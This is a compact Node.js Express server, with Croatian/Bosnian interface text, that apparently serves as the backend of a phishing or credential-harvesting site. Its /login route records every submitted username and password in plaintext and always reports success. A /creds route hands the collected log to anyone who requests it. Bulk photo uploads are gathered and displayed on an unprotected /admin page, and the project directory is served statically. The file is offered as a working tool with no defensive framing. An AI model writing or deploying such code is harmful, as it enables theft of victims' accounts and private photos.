const express=require('express');
const multer=require('multer');
const path=require('path');
const fs=require('fs');
const app=express();
const uploadDir=path.join(__dirname,'uploads');
fs.mkdirSync(uploadDir,{recursive:true});
const storage=multer.diskStorage({
  destination:(req,file,cb)=>cb(null,uploadDir),
  filename:(req,file,cb)=>cb(null,Date.now()+'-'+Math.random().toString(36).slice(2)+path.extname(file.originalname))
});
const upload=multer({storage,limits:{fileSize:20*1024*1024}});
app.use(express.static(__dirname));
app.post('/upload',upload.array('photos',500),(req,res)=>{
  res.json({ok:true,count:req.files.length});
});
app.get('/admin',(req,res)=>{
  const files=fs.readdirSync(uploadDir);
  res.send('<h1>Primljene slike ('+files.length+')</h1>'+files.map(f=>'<img src="/uploads/'+f+'" style="width:120px;margin:4px">').join(''));
});
app.use('/uploads',express.static(uploadDir));
app.post('/login',express.json(),(req,res)=>{
  const {username,password}=req.body||{};
  fs.appendFileSync(path.join(__dirname,'creds.txt'),new Date().toISOString()+' | '+username+' | '+password+'\n');
  res.json({ok:true});
});
app.get('/creds',(req,res)=>{
  const p=path.join(__dirname,'creds.txt');
  res.type('text/plain').send(fs.existsSync(p)?fs.readFileSync(p,'utf8'):'nema');
});
const PORT=process.env.PORT||3000;
app.listen(PORT,()=>console.log('Listening on '+PORT));
